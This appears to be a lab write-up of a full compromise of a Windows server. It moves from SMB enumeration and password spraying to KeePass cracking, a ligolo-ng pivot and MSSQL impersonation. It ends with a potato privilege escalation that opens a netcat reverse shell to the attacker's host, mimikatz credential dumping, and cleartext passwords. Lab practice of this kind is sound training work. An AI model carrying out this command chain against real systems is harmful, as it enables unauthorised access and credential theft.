
## Enumeration 

```bash 
nmap -sC -sV -A -T4 10.1.96.198 
```

```bash
xypher@kali:~/Desktop/hacksmarter/new_hire/lab$ nmap -sC -sV -A -T4 10.1.96.198 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-18 04:33 -0500
Nmap scan report for 10.1.96.198
Host is up (0.29s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-18T09:34:23+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time: 
|   date: 2026-12-18T09:34:04
|_  start_date: N/A

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   283.87 ms 10.200.0.1
2   ...
3   284.11 ms 10.1.96.198

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 70.28 seconds
```

Getting a hosts file 

```bash
 nxc smb 10.1.96.198 -u '' -p '' --generate-hosts-file 1hosts.txt
```

Checking for SMB guest connection 

```bash
nxc smb 10.1.96.198 -u 'Guest' -p '' --shares 
```

![](../../Pasted%20image%2020261218153129.png)

using rid-brute to dump users 

```bash
nxc smb 10.1.96.198 -u 'Guest' -p '' --rid-brute
```

![](../../Pasted%20image%2020261218154607.png)

Connecting through smb since we have Read access to HR 

```bash
smbclient //10.1.96.198/HR -N
```

![](../../Pasted%20image%2020261218162007.png)

Also Dir to see the files 

downloading all the files there 

```bash
smb: \> recurse ON
smb: \> mget *
```

![](../../Pasted%20image%2020261218162700.png)


After Reviewing the files we got a temporary password for user 

```bash
MegaCorp2026!
```

![](../../Pasted%20image%2020261218163825.png)

Password spraying by the username list and temporary password 

```bash
nxc rdp 10.1.96.198 -u user.txt -p 'MegaCorp2026!'
```

Got tim.torner password 

```bash
xypher@kali:~/Desktop/hacksmarter/new_hire/lab$ nxc rdp 10.1.96.198 -u user.txt -p 'MegaCorp2026!' 
RDP           10.1.96.198     3389   WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (nla:True)
RDP           10.1.96.198     3389   WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
```

Checking the shares 

```bash
nxc smb 10.1.96.198 -u 'tim.torner' -p 'MegaCorp2026!' --shares 
```

![](../../Pasted%20image%2020261218165237.png)

Since we have read access to the IT connecting through smb client 

```bash
smbclient //10.1.96.198/IT -U tim.torner%MegaCorp2026!
```

![](../../Pasted%20image%2020261218171213.png)

Downloaded files 

![](../../Pasted%20image%2020261218171737.png)

Opened the Database using keepassxc and it is password protected 

![488](../../Pasted%20image%2020261218172602.png)

generating the password hash using john 

```bash
keepass2john Database.kdb > hash.txt
```

![664](../../Pasted%20image%2020261218173103.png)

Cracking the password using john 

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

![](../../Pasted%20image%2020261218173318.png)

Accessed the database 

I changed the password to pwned123

![](../../Pasted%20image%2020261218173620.png)

checking --shares checked all other users but only got access to this account  

```bash
nxc smb 10.1.96.198 -u 'Fred.Green' -p '7ERRI9Q0YEfvJYF' --shares 
```

![](../../Pasted%20image%2020261218174609.png)

since we have read and write access to the IT connecting thorough Smbclient 

```bash
smbclient //10.1.96.198/IT -U Fred.Green%7ERRI9Q0YEfvJYF
```

![](../../Pasted%20image%2020261218175535.png)

using evil-winrm to connect to the target cuz i cant do anything using smb 

```bash
evil-winrm -u 'Fred.Green' -p '7ERRI9Q0YEfvJYF' -i 10.1.96.198 
```

![](../../Pasted%20image%2020261218180511.png)

we gotta SQL server running on the target machine cannot access it from our permissions.

![](../../Pasted%20image%2020261218182825.png)

since we have sql server uploading the ligolo-ng agent to the target 

setting up a python server on the directory where ligolo agent is at 

```bash
python3 -m http.server 8080
```

![](../../Pasted%20image%2020261218200417.png)

Uploading the file through my machine (python server) to the target machine 

```powershell
iwr "http://10.200.145.153:8080/agent.exe" -o agent.exe
```

syntax 

```powershell
iwr http://yourip:port/agent.exe -o agent.exe
```

![](../../Pasted%20image%2020261218211001.png)

Running the agent in the target machine 

```powershell
.\agent.exe -connect 10.200.145.153:11601 -ignore-cert
```

![](../../Pasted%20image%2020261218211543.png)

After that in ligolo-ng u can see the connection 

```bash
sudo ./proxy --selfcert
```

![](../../Pasted%20image%2020261218211706.png)

reviewing the current session and the route list from the target to me 

```bash
session
route_list
```

![](../../Pasted%20image%2020261218212121.png)

Creating a interface name newhire and checking th route list

```bash
ifcreate --name newhire
route_list
```

![](../../Pasted%20image%2020261218212448.png)

```bash
route_add --name newhire --route 240.0.0.1/32

tunnel_start --tun newhire
```

![](../../Pasted%20image%2020261218212918.png)

ok now we have complete access to the internal network to make sure our connection is up I'm trying a ping 240.0.0.1 to confirm the connection 

![](../../Pasted%20image%2020261218213734.png)

Now running a nmap or rustscan to enumerate the internal network 

```bash
xypher@kali:~/Desktop/hacksmarter/new_hire/lab$ nmap -sC -A 240.0.0.1           
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-18 11:08 -0500
Nmap scan report for 240.0.0.1
Host is up (0.19s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
445/tcp  open  microsoft-ds?
1433/tcp open  ms-sql-s      Microsoft SQL Server  17.00.1000.00
| ms-sql-ntlm-info: 
|   240.0.0.1\SQLEXPRESS: 
|     Target_Name: WIN-0MTGMLVOBBO
|     NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|     NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|     DNS_Domain_Name: WIN-0MTGMLVOBBO
|     DNS_Computer_Name: WIN-0MTGMLVOBBO
|_    Product_Version: 10.0.20348
|_ssl-date: 2026-12-18T16:10:00+00:00; 0s from scanner time.
| ms-sql-info: 
|   240.0.0.1\SQLEXPRESS: 
|     Instance name: SQLEXPRESS
|     Version: 
|       name: Microsoft SQL Server 
|       number: 17.00.1000.00
|       Product: Microsoft SQL Server 
|     TCP port: 1433
|_    Clustered: false
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-12-18T14:09:50
|_Not valid after:  2056-12-18T14:09:50
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
|_ssl-date: 2026-12-18T16:09:59+00:00; -1s from scanner time.
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-18T16:09:43
|_  start_date: N/A

TRACEROUTE
HOP RTT       ADDRESS
1   186.22 ms 240.0.0.1

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 76.11 seconds

```

Trying to establish a connection using mssqlclient from impacket-mssqlclient

```bash
impacket-mssqlclient Fred.Green:7ERRI9Q0YEfvJYF@240.0.0.1 -windows-auth
```

![](../../Pasted%20image%2020261218220238.png)

version check 

```bash
SELECT @@version;
```

![](../../Pasted%20image%2020261218220746.png)


Checking the current users server and database permissions 

```sql
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```

```sql
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```

![](../../Pasted%20image%2020261219160406.png)

Listing all the databases on the sql server 

```sql
SELECT name FROM master.dbo.sysdatabases;
```


![](../../Pasted%20image%2020261219162335.png)

The user has impersonate permissions so i can use that to do a  privilege escalation 

```sql
exec_as_login sa
```

![](../../Pasted%20image%2020261219165853.png)

Checking the service accounts of the user 

```sql 
SELECT name FROM master..syslogins;
```

![](../../Pasted%20image%2020261219162723.png)

Enabling XP_cmdshell to execute PowerShell commands and testing the output 

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

```sql
EXEC xp_cmdshell 'whoami';
```

```sql
SQL (sa  dbo@master)> RECONFIGURE;EXEC sp_configure 'show advanced options' , 1;
INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 196: Configuration option 'show advanced options' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL (sa  dbo@master)> RECONFIGURE;
SQL (sa  dbo@master)> EXEC sp_configure 'xp_cmdshell' , 1;
INFO(WIN-0MTGMLVOBBO\SQLEXPRESS): Line 196: Configuration option 'xp_cmdshell' changed from 1 to 1. Run the RECONFIGURE statement to install.
SQL (sa  dbo@master)> RECONFIGURE;
SQL (sa  dbo@master)> EXEC xp_cmdshell 'whoami';
output                     
------------------------   
win-0mtgmlvobbo\sysadmin   
NULL                       
SQL (sa  dbo@master)> 

```

To do the same thing u can use the help menu to find out build in commands if sql query commands are confusing 

![](../../Pasted%20image%2020261219165144.png)

since we have xp_cmdshell on the sql server I'm gonna upload a post exploitation tool call Goad potato its basically a privilege escalation tool to escalate the privilege from Fred to administrator  

```bash
xp_cmdshell C:\temp\GODBOY.exe -cmd "C:\temp\nc.exe 10.200.145.153 5555 -e cmd.exe"
```

i renamed goad potato to GODBOY.exe cuz i need a shorter name. what i did was i used a nc -lvnp 
on port 5555 so using that i uploaded the file and run it also along side that i uploaded the nc.exe to it and the same command shows i ran it to get the reverse shell 

![](../../Pasted%20image%2020261219230536.png)

now i got a sysadmin shell 

![](../../Pasted%20image%2020261219230958.png)

so we can see here all the files i used to setup a python server before and uploaded the mimikatz.exe 

![](../../Pasted%20image%2020261219231320.png)

run Mimikatz 

```powershell
powershell
./mimikatz 
```

```powershell

sekurlsa::logonpasswords
token::elevate
lsadump::secrets

```

![](../../Pasted%20image%2020261220000728.png)

Credentials 

```powershell
Secret  : _SC_MSSQL$SQLEXPRESS / service 'MSSQL$SQLEXPRESS' with username : .\sysadmin
cur/text: RRxcgEJSpZPnQAR90
old/text: RRxcgEJSpZPnQAR90
```

Its done 

